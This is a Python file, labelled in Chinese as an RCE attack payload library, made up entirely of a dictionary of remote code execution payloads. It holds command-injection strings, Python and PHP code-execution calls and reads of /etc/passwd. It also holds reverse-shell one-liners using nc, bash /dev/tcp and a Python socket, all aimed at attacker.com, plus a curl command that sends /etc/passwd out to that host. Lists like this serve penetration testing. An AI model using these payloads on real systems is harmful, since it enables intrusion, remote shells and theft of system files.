"""攻击载荷库 — RCE"""
RCE_PAYLOADS = {
    "command_injection": [
        "; id",
        "| whoami",
        "&& ls -la",
        "|| cat /etc/passwd",
        "$(whoami)",
        "`id`",
        "%0a whoami",
        "\n whoami",
    ],
    "python_rce": [
        "__import__('os').system('id')",
        "eval(\"__import__('os').system('ls')\")",
        "exec('import os; os.system(\"id\")')",
        "().__class__.__bases__[0].__subclasses__()",
    ],
    "php_rce": [
        "system('id')",
        "exec('whoami')",
        "shell_exec('ls -la')",
        "passthru('cat /etc/passwd')",
        "`id`",
    ],
    "reverse_shell": [
        "; nc -e /bin/bash attacker.com 4444",
        "| bash -i >& /dev/tcp/attacker.com/4444 0>&1",
        "&& python -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"attacker.com\",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])'",
    ],
    "file_read": [
        "; cat /etc/passwd",
        "| curl http://attacker.com/$(cat /etc/passwd)",
        "&& type C:\\Windows\\System32\\drivers\\etc\\hosts",
    ],
}
